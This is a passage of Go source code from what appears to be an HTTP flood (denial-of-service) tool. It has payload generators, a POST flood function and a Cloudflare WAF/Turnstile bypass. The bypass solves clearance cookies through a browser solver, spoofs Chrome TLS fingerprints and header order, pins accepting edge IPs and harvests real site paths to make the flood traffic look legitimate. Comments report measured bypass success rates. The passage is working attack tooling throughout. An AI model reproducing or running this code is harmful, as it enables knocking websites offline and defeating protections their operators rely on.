					rand.Intn(9999999), randString(8+rand.Intn(16)), randString(20+rand.Intn(100)))
			}
			sb.WriteString(`]}`)
			return sb.String()
		},
		// Deeply nested JSON
		func() string {
			depth := 20 + rand.Intn(30)
			var sb strings.Builder
			for i := 0; i < depth; i++ {
				fmt.Fprintf(&sb, `{"level_%d":{"data":"%s","nested":`, i, randString(50+rand.Intn(200)))
			}
			sb.WriteString(`{"end":true}`)
			for i := 0; i < depth; i++ {
				sb.WriteString(`}}`)
			}
			return sb.String()
		},
		// GraphQL-style query with large variables
		func() string {
			return fmt.Sprintf(
				`{"query":"mutation { updateUser(input: $input) { id status } }","variables":{"input":{"id":"%d","name":"%s","bio":"%s","settings":{"theme":"%s","lang":"%s","notifications":%t,"data":"%s"}}}}`,
				rand.Intn(9999999), randString(16), randString(3000+rand.Intn(5000)),
				randString(8), randString(5), rand.Intn(2) == 1, randString(1000+rand.Intn(4000)),
			)
		},
		// Auth/login brute-force style
		func() string {
			return fmt.Sprintf(
				`{"email":"%s","password":"%s","mfa_code":"%06d","device_id":"%s","fingerprint":"%s"}`,
				randEmail(), randString(16+rand.Intn(32)), rand.Intn(999999),
				randString(36), randString(64),
			)
		},
		// Search/filter with many params
		func() string {
			var sb strings.Builder
			sb.WriteString(`{"action":"search","filters":{`)
			n := 20 + rand.Intn(50)
			for i := 0; i < n; i++ {
				if i > 0 {
					sb.WriteByte(',')
				}
				fmt.Fprintf(&sb, `"%s":"%s"`, randString(5+rand.Intn(10)), randString(10+rand.Intn(100)))
			}
			sb.WriteString(fmt.Sprintf(`},"page":%d,"limit":%d,"sort":"%s"}`,
				rand.Intn(10000), 100+rand.Intn(900), randString(8)))
			return sb.String()
		},
	}
	return generators[rand.Intn(len(generators))]()
}

func httpAPIFlood(targetURL string, client *http.Client) error {
	body := genAPIPayload()

	// Randomly append an API-like path
	fullURL := targetURL + apiEndpoints[rand.Intn(len(apiEndpoints))]

	req, err := http.NewRequest("POST", fullURL, strings.NewReader(body))
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Content-Length", strconv.Itoa(len(body)))
	req.Header.Set("User-Agent", randUA())
	req.Header.Set("Accept", "application/json")
	req.Header.Set("X-Request-ID", randString(32))
	req.Header.Set("Authorization", "Bearer "+randString(64))
	req.Header.Set("Origin", targetURL)

	resp, err := client.Do(req)
	if err != nil {
		return err
	}
	io.Copy(io.Discard, resp.Body)
	resp.Body.Close()
	// DELIVERED = origin (or its cache) answered at all; CONFIRMED = 2xx.
	totalDelivered.Add(1)
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		totalNonSucc.Add(1)
	} else {
		totalOK.Add(1)
	}
	return nil
}

// ── Cloudflare Turnstile / WAF Bypass (cfbypass) ──
//
// cf_clearance is bound to (exit IP, User-Agent). A cookie solved through
// one route is worthless on another, so every flood route (a proxy, or
// direct) gets its OWN solution: we ask the self-hosted cf-solver to drive
// a real Chrome through THAT route and reuse the returned User-Agent +
// cookies verbatim on every request sent through the same route. Solutions
// are cached and refreshed before expiry (cf_clearance lives ~30m-h).
//
// Solver (github.com/FmcStore/cf-solver) endpoints used:
//   POST {base}/cfsolver/waf        -> cf_clearance + cookies + userAgent
//   POST {base}/cfsolver/turnstile  -> turnstile token (only with -sk)

const (
	cfSolverConcurrency = 5 // matches the solver's browserLimit
	cfSolveRetries      = 3
	cfValidFor          = 18 * time.Minute
	cfSolveTimeout      = 100 * time.Second
)

var (
	solverBase      = "http://127.0.0.1:9898"
	solverSiteKey   = ""
	cfConnsPerRoute = 8
	cfPostPct       = 0

	cfCheckOn      = true
	cfCheckConc    = 256
	cfCheckTimeout = 5 * time.Second

	// HTTP/2 stream multiplexing. "auto" keeps h1.1 whenever a cf_clearance
	// is in play: Cloudflare validates that cookie against the HTTP/2 frame
	// fingerprint, and tls-client's frame layout is not Chrome-identical, so
	// clearance + h2 comes back 403 every time. Without a clearance the same
	// h2 client sails through the WAF and multiplexes ~250 streams per TCP
	// connection, which is the only way to lift per-IP request volume.
	cfH2Mode = "auto"
	cfUseH2  bool

	cfMu       sync.Mutex
	cfSolMap   = map[string]*cfSolution{}
	cfSem      = make(chan struct{}, cfSolverConcurrency)
	cfWarmOK   atomic.Int32
	cfWarmFail atomic.Int32
	cfBlocked  atomic.Int64

	cfProfile   = profiles.Chrome_133
	cfTLSAuto   = true
	cfPathMu    sync.Mutex
	cfPathPool  []string
	cfPathReady bool

	// cfnaked — the solver-free variant. Clearances are either pasted in
	// (-cfck / -cfckfile) or the run goes cookieless.
	cfNakedIsOn   bool
	cfNakedUA     = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36"
	cfNakedGlobal *cfSolution
	cfNakedPer    = map[string]*cfSolution{}
	cfNakedMu     sync.RWMutex
)

// cfPool holds one Chrome-fingerprinted client per route. tls-client replays
// a real Chrome TLS ClientHello (JA3/JA4), which is what Cloudflare checks
// when validating a solved cf_clearance. We force HTTP/1.1: Cloudflare
// strictly rejects mismatched HTTP/2 fingerprints, but on h1.1 it only
// validates that the TLS handshake is a genuine Chrome — so Chrome uTLS +
// h1.1 passes where h2 and stock Go crypto/tls get walled off.
var cfPool []*cfRouteClient

type cfRouteClient struct {
	proxy     string
	pinned    bool
	solSeeded bool
	mu        sync.RWMutex
	client    tlsclient.HttpClient
	edgeIP    string
	jar       *cookiejar.Jar // cfnaked only: keeps __cf_bm/_cfuvid fresh
}

func (c *cfRouteClient) get() tlsclient.HttpClient {
	c.mu.RLock()
	defer c.mu.RUnlock()
	return c.client
}

func (c *cfRouteClient) set(cl tlsclient.HttpClient, ip string) {
	c.mu.Lock()
	c.client = cl
	c.edgeIP = ip
	c.mu.Unlock()
}

// cfNewClient builds a Chrome-fingerprinted client. When edgeIP is set the
// dialer always connects to that Cloudflare edge while SNI/Host stay on the
// real hostname — a solved cf_clearance is only honoured by the edge that
// issued it, and Cloudflare returns several anycast IPs for a zone.
func cfNewClient(proxy, edgeIP string, jar *cookiejar.Jar) (tlsclient.HttpClient, error) {
	opts := []tlsclient.HttpClientOption{
		tlsclient.WithClientProfile(cfProfile),
		tlsclient.WithInsecureSkipVerify(),
		tlsclient.WithDisableHttp3(),
		tlsclient.WithTimeoutSeconds(10),
		tlsclient.WithNotFollowRedirects(),
		tlsclient.WithTransportOptions(&tlsclient.TransportOptions{
			MaxConnsPerHost:     cfConnsPerRoute,
			MaxIdleConnsPerHost: cfConnsPerRoute,
			MaxIdleConns:        cfConnsPerRoute,
		}),
	}
	if !cfUseH2 {
		// h1.1 is required while a clearance is replayed; see cfH2Mode.
		opts = append(opts, tlsclient.WithForceHttp1())
	}
	if proxy != "" {
		opts = append(opts, tlsclient.WithProxyUrl(proxy))
	}
	if jar != nil {
		opts = append(opts, tlsclient.WithCookieJar(jar))
	}
	if edgeIP != "" {
		pin := edgeIP
		opts = append(opts, tlsclient.WithDialContext(func(ctx context.Context, network, addr string) (net.Conn, error) {
			_, port, err := net.SplitHostPort(addr)
			if err != nil {
				port = "443"
			}
			d := net.Dialer{Timeout: 8 * time.Second}
			return d.DialContext(ctx, "tcp", net.JoinHostPort(pin, port))
		}))
	}
	return tlsclient.NewHttpClient(tlsclient.NewNoopLogger(), opts...)
}

// cfResolveIPs returns the IPv4 addresses Cloudflare publishes for a host.
func cfResolveIPs(host string) []string {
	ips, err := net.LookupIP(host)
	if err != nil {
		return nil
	}
	out := make([]string, 0, len(ips))
	for _, ip := range ips {
		if v4 := ip.To4(); v4 != nil {
			out = append(out, v4.String())
		}
	}
	return out
}

// cfCheckRoutes drops routes whose proxy cannot reach the target at all. A
// route counts as alive when the request produces any HTTP response (403 and
// 429 included) — that still proves the proxy dials, resolves and tunnels.
// Dead routes are the single biggest throughput sink in a big proxy list: they
// burn a dial timeout per attempt and never carry a request.
func cfCheckRoutes(targetURL string, entries []*cfRouteClient, conc int, timeout time.Duration) []*cfRouteClient {
	if conc < 1 {
		conc = 256
	}
	sem := make(chan struct{}, conc)
	alive := make([]bool, len(entries))
	var wg sync.WaitGroup
	for i, e := range entries {
		wg.Add(1)
		sem <- struct{}{}
		go func(i int, e *cfRouteClient) {
			defer wg.Done()
			defer func() { <-sem }()
			req, err := fhttp.NewRequest("GET", targetURL, nil)
			if err != nil {
				return
			}
			ctx, cancel := context.WithTimeout(context.Background(), timeout)
			defer cancel()
			req = req.WithContext(ctx)
			req.Header.Set("User-Agent", cfNakedUA)
			req.Header.Set("Accept", "*/*")
			resp, err := e.get().Do(req)
			if err != nil {
				return
			}
			io.Copy(io.Discard, resp.Body)
			resp.Body.Close()
			alive[i] = true
		}(i, e)
	}
	wg.Wait()
	out := make([]*cfRouteClient, 0, len(entries))
	for i, e := range entries {
		if alive[i] {
			out = append(out, e)
		}
	}
	return out
}

// cfPruneRoutes runs the check and replaces the pool, reporting what survived.
func cfPruneRoutes(targetURL string) bool {
	total := len(cfPool)
	if total < 2 {
		return true
	}
	t0 := time.Now()
	kept := cfCheckRoutes(targetURL, cfPool, cfCheckConc, cfCheckTimeout)
	cfPool = kept
	if len(kept) == 0 {
		fmt.Fprintf(os.Stderr, "\n \033[31m✗\033[0m no proxy route reached the target (%d tested)\n\n", total)
		return false
	}
	fmt.Printf(" \033[32m✓\033[0m Routes alive: \033[1m%d\033[0m/%d (%d%% dropped) in %s\033[0m\n",
		len(kept), total, 100-(len(kept)*100/total), time.Since(t0).Round(time.Second))
	return true
}

// cfProbeOnce sends one request through a candidate client and reports whether
// Cloudflare accepted the session (anything except a challenge counts).
func cfProbeOnce(cl tlsclient.HttpClient, targetURL string, sol *cfSolution) bool {
	req, err := fhttp.NewRequest("GET", targetURL, nil)
	if err != nil {
		return false
	}
	cfApplyChromeHeaders(req, sol, targetURL, "", false)
	resp, err := cl.Do(req)
	if err != nil {
		if os.Getenv("CF_DEBUG") != "" {
			fmt.Fprintf(os.Stderr, "[cf] probe error: %v\n", err)
		}
		return false
	}
	io.Copy(io.Discard, resp.Body)
	resp.Body.Close()
	if os.Getenv("CF_DEBUG") != "" {
		fmt.Fprintf(os.Stderr, "[cf] probe status=%d mitigated=%q cookies=%d\n", resp.StatusCode, resp.Header.Get("cf-mitigated"), len(req.Header["Cookie"]))
	}
	return resp.Header.Get("cf-mitigated") == "" && resp.StatusCode != 403
}

// cfPinEdge finds the Cloudflare edge IP that accepts this route's clearance
// and rebuilds the route's client pinned to it. Without this, Go round-robins
// between the zone's anycast IPs and roughly half the traffic is rejected even
// though the cookie is valid.
func cfPinEdge(targetURL string, entry *cfRouteClient, sol *cfSolution) {
	u, err := url.Parse(targetURL)
	if err != nil || entry.proxy != "" {
		return // proxied routes pick their own exit; pinning is direct-mode only
	}
	ips := cfResolveIPs(u.Hostname())
	if len(ips) < 2 {
		return
	}
	for _, ip := range ips {
		cl, err := cfNewClient("", ip, entry.jar)
		if err != nil {
			continue
		}
		// The first request on a fresh connection frequently lands on a
		// challenge even when the edge accepts the session, so probe a few
		// times on new connections before calling the edge dead.
		accepted := false
		for attempt := 0; attempt < 3 && !accepted; attempt++ {
			if cfProbeOnce(cl, targetURL, sol) {
				accepted = true
				break
			}
			cl.CloseIdleConnections()
		}
		if accepted {
			if os.Getenv("CF_DEBUG") != "" {
				fmt.Fprintf(os.Stderr, "[cf] pinned edge %s (accepted)\n", ip)
			}
			old := entry.get()
			entry.set(cl, ip)
			if old != nil {
				old.CloseIdleConnections()
			}
			return
		}
		cl.CloseIdleConnections()
		if os.Getenv("CF_DEBUG") != "" {
			fmt.Fprintf(os.Stderr, "[cf] edge %s rejected\n", ip)
		}
	}
}

// profileForUA picks the tls-client Chrome profile closest to the version in
// the solver's User-Agent. Cloudflare compares the UA against the JA4 it sees;
// a Chrome/158 UA arriving with a Chrome/133 handshake is a cheap bot signal.
func profileForUA(ua string) profiles.ClientProfile {
	v := 0
	if i := strings.Index(ua, "Chrome/"); i >= 0 {
		rest := ua[i+len("Chrome/"):]
		for j := 0; j < len(rest) && rest[j] >= '0' && rest[j] <= '9'; j++ {
			v = v*10 + int(rest[j]-'0')
		}
	}
	switch {
	case v >= 154:
		return profiles.Chrome_154
	case v >= 152:
		return profiles.Chrome_152
	case v >= 150:
		return profiles.Chrome_150
	case v >= 146:
		return profiles.Chrome_146
	case v >= 144:
		return profiles.Chrome_144
	case v >= 133:
		return profiles.Chrome_133
	case v >= 131:
		return profiles.Chrome_131
	case v >= 124:
		return profiles.Chrome_124
	case v >= 120:
		return profiles.Chrome_120
	case v >= 117:
		return profiles.Chrome_117
	default:
		return profiles.Chrome_133
	}
}

// cfApplyChromeHeaders gives a request the exact header set and ordering a
// recent Chrome on Linux sends. Shared by the flood and the harvest request so
// they can never drift apart — a mismatched header set gets challenged at once.
func cfApplyChromeHeaders(req *fhttp.Request, sol *cfSolution, targetURL, pathHit string, hasBody bool) {
	req.Header.Set("User-Agent", sol.ua)
	if sol.cookie != "" {
		req.Header.Set("Cookie", sol.cookie)
	}
	// Client hints must agree with the UA version, otherwise Cloudflare's bot
	// management sees a Chrome UA that never sent sec-ch-ua and scores it as
	// automated regardless of a valid cf_clearance.
	uaVer := "133"
	if i := strings.Index(sol.ua, "Chrome/"); i >= 0 {
		rest := sol.ua[i+len("Chrome/"):]
		if j := strings.IndexByte(rest, '.'); j > 0 {
			uaVer = rest[:j]
		}
	}
	req.Header.Set("sec-ch-ua", `"Chromium";v="`+uaVer+`", "Google Chrome";v="`+uaVer+`", "Not?A_Brand";v="99"`)
	req.Header.Set("sec-ch-ua-mobile", "?0")
	req.Header.Set("sec-ch-ua-platform", `"Linux"`)
	fetchSite := "none"
	if pathHit != "" {
		fetchSite = "same-origin"
		req.Header.Set("Referer", targetURL)
	}
	req.Header.Set("Sec-Fetch-Site", fetchSite)
	req.Header.Set("Sec-Fetch-Mode", "navigate")
	req.Header.Set("Sec-Fetch-User", "?1")
	req.Header.Set("Sec-Fetch-Dest", "document")
	req.Header.Set("Upgrade-Insecure-Requests", "1")
	req.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7")
	req.Header.Set("Accept-Language", "en-US,en;q=0.9")
	req.Header.Set("Accept-Encoding", "gzip, deflate, br, zstd")
	if hasBody {
		req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	}
	// Chrome's real header order — h1 servers and WAFs compare this too.
	req.Header[fhttp.HeaderOrderKey] = []string{
		"host", "connection", "content-length",
		"sec-ch-ua", "sec-ch-ua-mobile", "sec-ch-ua-platform",
		"upgrade-insecure-requests", "user-agent", "accept",
		"sec-fetch-site", "sec-fetch-mode", "sec-fetch-user", "sec-fetch-dest",
		"referer", "accept-encoding", "accept-language", "cookie",
	}
}

// cfHarvest pulls real same-origin links out of the target page through the
// route's own solved session, so the flood can hit paths that actually exist on
// the site instead of only a random cache-buster on the root. A wall of
// "?cb=<random>" on one URL is the cheapest scanner signature there is.
func cfHarvest(targetURL string, entry *cfRouteClient, sol *cfSolution) {
	base, err := url.Parse(targetURL)
	if err != nil {
		return
	}
	req, err := fhttp.NewRequest("GET", targetURL, nil)
	if err != nil {
		return
	}
	cfApplyChromeHeaders(req, sol, targetURL, "", false)

	var body []byte
	for attempt := 0; attempt < 4; attempt++ {
		resp, err := entry.get().Do(req)
		if err != nil {
			if os.Getenv("CF_DEBUG") != "" {
				fmt.Fprintf(os.Stderr, "[cf] harvest attempt %d: %v\n", attempt+1, err)
			}
			continue
		}
		body, _ = io.ReadAll(io.LimitReader(resp.Body, 512*1024))
		resp.Body.Close()
		if os.Getenv("CF_DEBUG") != "" {
			fmt.Fprintf(os.Stderr, "[cf] harvest attempt %d: status=%d len=%d\n", attempt+1, resp.StatusCode, len(body))
		}
		if resp.StatusCode < 400 {
			break
		}
		// Blocked on this edge — drop the connection so the next attempt lands
		// somewhere else.
		entry.get().CloseIdleConnections()
		body = nil
	}
	if len(body) == 0 {
		return
	}

	re := regexp.MustCompile(`(?i)(?:href|src|action)\s*=\s*["']([^"'#\s]{1,180})["']`)
	out := make([]string, 0, 64)
	seen := map[string]bool{}
	for _, m := range re.FindAllStringSubmatch(string(body), -1) {
		u, err := url.Parse(m[1])
		if err != nil {
			continue
		}
		r := base.ResolveReference(u)
		if r.Host != base.Host {
			continue
		}
		p := r.Path
		if p == "" || p == "/" || seen[p] {
			continue
		}
		seen[p] = true
		out = append(out, p)
		if len(out) >= 64 {
			break
		}
	}
	cfPathMu.Lock()
	cfPathPool = out
	cfPathMu.Unlock()
	if os.Getenv("CF_DEBUG") != "" {
		fmt.Fprintf(os.Stderr, "[cf] harvested %d same-origin paths\n", len(out))
	}
}

// cfPickPath returns a harvested same-origin path, or "" when none are known.
func cfPickPath() string {
	cfPathMu.Lock()
	defer cfPathMu.Unlock()
	if len(cfPathPool) == 0 {
		return ""
	}
	return cfPathPool[rand.Intn(len(cfPathPool))]
}

// cfOrigin strips any path off the target so harvested paths can be appended.
func cfOrigin(targetURL string) string {
	if u, err := url.Parse(targetURL); err == nil {
		return u.Scheme + "://" + u.Host
	}
	return strings.TrimRight(targetURL, "/")
}

// buildCFPool creates one Chrome-fingerprinted client per route, hard-capped
// to cfConnsPerRoute live connections. Measured behaviour against a real
// managed challenge: a solved cf_clearance is only honoured on the connection
// it was issued over. With 1 conn/route delivery is ~99% but ~4 req/s; at 4
// conns/route it's ~72% at ~13 delivered req/s. Beyond that Cloudflare starts
// refusing the clearance, so a small cap per route beats a wide one — power
// comes from the number of routes, not from hammering a single exit IP.
// resolveCFH2 decides the wire protocol for the CF methods before the client
// pool is built. Replaying a clearance forces HTTP/1.1 unless the operator
// insists otherwise: Cloudflare ties cf_clearance to the HTTP/2 frame
// fingerprint, and tls-client does not reproduce Chrome's frame sequence, so
// h2 + clearance is a guaranteed 403 (measured: 8075/8075 rejected, same
// clearance and same exit IP delivered 82/82 over h1.1).
func resolveCFH2(hasClearance bool) {
	switch cfH2Mode {
	case "on", "1", "true", "yes", "h2":
		cfUseH2 = true
	case "off", "0", "false", "no", "h1":
		cfUseH2 = false
	default: // auto
		cfUseH2 = !hasClearance
	}
	if cfUseH2 && hasClearance {
		fmt.Fprintf(os.Stderr, "  \033[33m!\033[0m -cfh2 on with a clearance: Cloudflare usually rejects h2 here (403)\n")
	}
}

// buildCFPool creates one Chrome-fingerprinted client per proxy route.
func buildCFPool(routes []string) {
	cfPool = cfPool[:0]
	if len(routes) == 0 {
		return
	}
	if cfConnsPerRoute < 1 {
		cfConnsPerRoute = 1
	}
	for _, p := range routes {
		// A cookie jar only makes sense for the solver-free method: there the
		// clearance lives in the jar instead of a hand-set Cookie header, and
		// Cloudflare's rotators (__cf_bm, _cfuvid) get refreshed per route.
		var jar *cookiejar.Jar
		if cfNakedIsOn {
			jar, _ = cookiejar.New(nil)
		}
		c, err := cfNewClient(p, "", jar)
		if err != nil {
			continue
		}
		cfPool = append(cfPool, &cfRouteClient{proxy: p, client: c, jar: jar})
	}
}

type cfSolution struct {
	ua      string
	cookie  string // full Cookie header value (all cookies incl cf_clearance)
	token   string // turnstile response token, when -sk is set
	fetched time.Time
}

type cfSolverResp struct {
	Status bool   `json:"status"`
	Token  string `json:"token"`
	Result struct {
		UserAgent string `json:"userAgent"`
		CFClear   string `json:"cfClearance"`
		Token     string `json:"token"`
		Solved    bool   `json:"solved"`
		Cookies   []struct {
			Name  string `json:"name"`
			Value string `json:"value"`
		} `json:"cookies"`
	} `json:"result"`
}

func cfRouteKey(proxy string) string {
	if proxy == "" {
		return "direct"
	}
	return proxy
}

// cfPostJSON is a tiny JSON POST helper for talking to the cf-solver.
func cfPostJSON(endpoint string, payload map[string]any, out any) error {
	body, err := json.Marshal(payload)
	if err != nil {
		return err
	}
	req, err := http.NewRequest("POST", endpoint, bytes.NewReader(body))
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("User-Agent", "slayer7-cfsolver/1.0")

	client := &http.Client{Timeout: cfSolveTimeout}
	resp, err := client.Do(req)
	if err != nil {
		return fmt.Errorf("solver request: %w", err)
	}
	defer resp.Body.Close()

	raw, err := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	if err != nil {
		return err
	}
	if resp.StatusCode == http.StatusTooManyRequests {
		return errors.New("solver at capacity (429)")
	}
	if resp.StatusCode != http.StatusOK {
		return fmt.Errorf("solver returned %d", resp.StatusCode)
	}
	return json.Unmarshal(raw, out)
}

// cfSolve drives a real browser through the route's proxy (or direct) and
// captures the cf_clearance cookie + the exact User-Agent it was issued to.
func cfSolve(targetURL, proxy string) (*cfSolution, error) {
	cfSem <- struct{}{}
	defer func() { <-cfSem }()

	payload := map[string]any{"url": targetURL, "timeout": 90000}
	if proxy != "" {
		payload["proxy"] = proxy
	}

	var out cfSolverResp
	if err := cfPostJSON(solverBase+"/cfsolver/waf", payload, &out); err != nil {
		return nil, err
	}
	if !out.Status || !out.Result.Solved {
		return nil, fmt.Errorf("solver failed (status=%t solved=%t)", out.Status, out.Result.Solved)
	}
	ua := out.Result.UserAgent
	if ua == "" {
		// No challenge to solve (plain CF-proxied site): fall back to a normal
		// Chrome UA so the flood still carries a browser fingerprint.
		ua = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36"
	}

	var cookieParts []string
	seen := make(map[string]bool)
	addCookie := func(name, val string) {
		if name == "" || val == "" || seen[name] {
			return
		}
		seen[name] = true
		cookieParts = append(cookieParts, name+"="+val)
	}
	for _, c := range out.Result.Cookies {
		addCookie(c.Name, c.Value)
	}
	// cf_clearance from the explicit field wins over the cookies array copy
	if out.Result.CFClear != "" {
		seen["cf_clearance"] = true
		cookieParts = append(cookieParts, "cf_clearance="+out.Result.CFClear)
	}
	cookie := strings.Join(cookieParts, "; ")
	// An empty cookie is legitimate: the target may be CF-proxied but not
	// challenge-gated, in which case there is nothing to clear.

	sol := &cfSolution{ua: ua, cookie: cookie, fetched: time.Now()}

	// Optional turnstile token — injected into POST payloads when -sk is set.
	if solverSiteKey != "" {
		var ts cfSolverResp
		if err := cfPostJSON(solverBase+"/cfsolver/turnstile", map[string]any{
			"url": targetURL, "sitekey": solverSiteKey,
		}, &ts); err == nil && ts.Status {
			if ts.Token != "" {
				sol.token = ts.Token
			} else {
				sol.token = ts.Result.Token
			}
		}
	}

	return sol, nil
}

// cfGet returns a fresh solution for a route, solving on demand and caching.
func cfGet(targetURL, proxy string) (*cfSolution, error) {
	key := cfRouteKey(proxy)
	cfMu.Lock()
	if s, ok := cfSolMap[key]; ok && time.Since(s.fetched) < cfValidFor {
		cfMu.Unlock()
		return s, nil
	}
	cfMu.Unlock()

	var lastErr error
	for i := 0; i < cfSolveRetries; i++ {
		s, err := cfSolve(targetURL, proxy)
		if err == nil {
			cfMu.Lock()
			cfSolMap[key] = s
			cfMu.Unlock()
			return s, nil
		}
		lastErr = err
		time.Sleep(time.Duration(500*(i+1)) * time.Millisecond)
	}
	return nil, lastErr
}

// distinctRoutes returns the unique routes (proxy values, "" = direct) for
// the current client pool. These are what cfGet/cfSolve pass to the solver,
// so the solver drives the browser through the SAME route the flood uses.
func distinctRoutes() []string {
	seen := make(map[string]bool)
	var out []string
	for _, p := range clientProxy {
		k := cfRouteKey(p)
		if !seen[k] {
			seen[k] = true
			out = append(out, p)
		}
	}
	return out
}

// cfWarm pre-solves up to limit distinct routes so the run starts hot.
func cfWarm(targetURL string, routes []string, limit int) (solved, failed int) {
	if limit > len(routes) {
		limit = len(routes)
	}
	var wg sync.WaitGroup
	for i := 0; i < limit; i++ {
		wg.Add(1)
		go func(p string) {
			defer wg.Done()
			if _, err := cfGet(targetURL, p); err != nil {
				cfWarmFail.Add(1)
			} else {
				cfWarmOK.Add(1)
			}
		}(routes[i])
	}
	wg.Wait()
	return int(cfWarmOK.Load()), int(cfWarmFail.Load())
}

// genCFPayload returns a heavier-than-usual form body: many fields, large
// values, and an optional multi-hundred-KB base64 blob.
func genCFPayload() string {
	var sb strings.Builder
	n := 100 + rand.Intn(400)
	for i := 0; i < n; i++ {
		if i > 0 {
			sb.WriteByte('&')
		}
		sb.WriteString(randString(3 + rand.Intn(10)))
		sb.WriteByte('=')
		sb.WriteString(randString(10 + rand.Intn(200)))
	}
	if rand.Intn(2) == 0 {
		size := 32768 + rand.Intn(131072) // 32-160 KB blob
		blob := make([]byte, size)
		rand.Read(blob)
		sb.WriteString("&blob=" + base64.StdEncoding.EncodeToString(blob))
	}
	return sb.String()
}

// ── cfnaked: clearance replay without a solver ──

// cfParseCookieHeader turns a Cookie header value into jar cookies.
func cfParseCookieHeader(raw string) []*fhttp.Cookie {
	out := make([]*fhttp.Cookie, 0, 8)
	for _, part := range strings.Split(raw, ";") {
		part = strings.TrimSpace(part)
		if part == "" {
			continue
		}
		name, val, ok := strings.Cut(part, "=")
		if !ok || strings.TrimSpace(name) == "" {
			continue
		}
		out = append(out, &fhttp.Cookie{Name: strings.TrimSpace(name), Value: strings.TrimSpace(val)})
	}
	return out
}

func cfStripCookiePrefix(s string) string {
	s = strings.TrimSpace(s)
	if strings.HasPrefix(strings.ToLower(s), "cookie:") {
		s = strings.TrimSpace(s[len("cookie:"):])
	}
	return s
}

// cfNakedSolution returns the clearance tied to a route. Per-route entries win
// over the global one, because a cf_clearance is only valid from the exit IP
// it was minted on.
func cfNakedSolution(proxy string) *cfSolution {
	cfNakedMu.RLock()
	defer cfNakedMu.RUnlock()
	if s, ok := cfNakedPer[cfRouteKey(proxy)]; ok {
		return s
	}
	return cfNakedGlobal
}

// cfSeedJar loads a route's clearance into its cookie jar exactly once, so
// Cloudflare's rolling cookies (__cf_bm, _cfuvid) stay bound to that route.
func cfSeedJar(entry *cfRouteClient, targetURL string, sol *cfSolution) {
	entry.mu.Lock()
	defer entry.mu.Unlock()
	if entry.solSeeded || entry.jar == nil {
		return
	}
	entry.solSeeded = true
	if sol.cookie == "" {
		return
	}
	u, err := url.Parse(targetURL)
	if err != nil {
		return
	}
	entry.jar.SetCookies(u, cfParseCookieHeader(sol.cookie))
}

// cfLoadClearanceFile parses the -cfckfile format:
//
//	cookie=cf_clearance=...; __cf_bm=...   (global cookie)
//	ua=Mozilla/5.0 ...                     (global User-Agent)
//	<bare cookie header>                   (global cookie)
//	proxy|cookie|ua                        (per route, "direct" for no proxy)
func cfLoadClearanceFile(path string) (map[string]*cfSolution, *cfSolution, error) {
	raw, err := os.ReadFile(path)
	if err != nil {
		return nil, nil, err
	}
	per := map[string]*cfSolution{}
	g := &cfSolution{ua: cfNakedUA, fetched: time.Now()}
	for _, line := range strings.Split(string(raw), "\n") {
		line = strings.TrimSpace(strings.TrimSuffix(line, "\r"))
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		if strings.Contains(line, "|") {
			parts := strings.SplitN(line, "|", 3)
			route := strings.TrimSpace(parts[0])
			if strings.EqualFold(route, "direct") {
				route = ""
			}
			s := &cfSolution{ua: cfNakedUA, fetched: time.Now()}
			if len(parts) > 1 {
				s.cookie = cfStripCookiePrefix(parts[1])
			}
			if len(parts) > 2 && strings.TrimSpace(parts[2]) != "" {
				s.ua = strings.TrimSpace(parts[2])
			}
			per[cfRouteKey(route)] = s
			continue
		}
		low := strings.ToLower(line)
		switch {
		case strings.HasPrefix(low, "cookie="):
			g.cookie = cfStripCookiePrefix(line[len("cookie="):])
		case strings.HasPrefix(low, "ua="):
			g.ua = strings.TrimSpace(line[len("ua="):])
		case strings.HasPrefix(low, "user-agent="):
			g.ua = strings.TrimSpace(line[len("user-agent="):])
		default:
			g.cookie = cfStripCookiePrefix(line)
		}
	}
	return per, g, nil
}

// cfPrepare picks a route's client and clearance, pins the route to the
// Cloudflare edge that accepts the session, and harvests real same-origin
// paths once. useSolver toggles between solving a fresh clearance and
// replaying a supplied one.
func cfPrepare(targetURL string, id int, useSolver bool) (*cfRouteClient, *cfSolution, error) {
	if len(cfPool) == 0 {
		return nil, nil, errors.New("cfbypass: no Chrome clients built (check solver/proxy)")
	}
	entry := cfPool[id%len(cfPool)]

	var sol *cfSolution
	if useSolver {
		s, err := cfGet(targetURL, entry.proxy)
		if err != nil {
			return nil, nil, fmt.Errorf("cf solve: %w", err)
		}
		sol = s
	} else {
		s := cfNakedSolution(entry.proxy)
		if s == nil {
			return nil, nil, errors.New("cfnaked: no clearance for this route")
		}
		cfSeedJar(entry, targetURL, s)
		// The jar carries the cookies from here on; blank the header copy so
		// the request never ends up with two Cookie headers.
		cp := *s
		cp.cookie = ""
		sol = &cp
	}

	// Pin the route to the Cloudflare edge that accepts this clearance. Done
	// lazily once per route; until then the unpinned client is used.
	entry.mu.RLock()
	needPin := !entry.pinned
	entry.mu.RUnlock()
	if needPin {
		entry.mu.Lock()
		first := !entry.pinned
		entry.pinned = true
		entry.mu.Unlock()
		if first {
			cfPinEdge(targetURL, entry, sol)
		}
	}

	// Harvest the site's real links once, through the solved session, so the
	// flood mixes genuine paths into the traffic.
	cfPathMu.Lock()
	needHarvest := !cfPathReady
	cfPathReady = true
	cfPathMu.Unlock()
	if needHarvest {
		cfHarvest(targetURL, entry, sol)
	}
	return entry, sol, nil
}

// cfBypass floods the target through the route's Chrome-fingerprinted client
// with the route's solved cf_clearance attached, so the requests clear
// Cloudflare's Turnstile / WAF shield and hit origin.
func cfBypass(targetURL string, id int) error {
	entry, sol, err := cfPrepare(targetURL, id, true)
	if err != nil {
		return err
	}
	return cfFloodOnce(targetURL, entry, sol)
}

// cfBypassNaked is the same flood with no solver in the loop: the clearance is
// supplied by the operator (-cfck / -cfckfile) or omitted entirely, and the
// only thing between the request and origin is the fingerprint work.
func cfBypassNaked(targetURL string, id int) error {
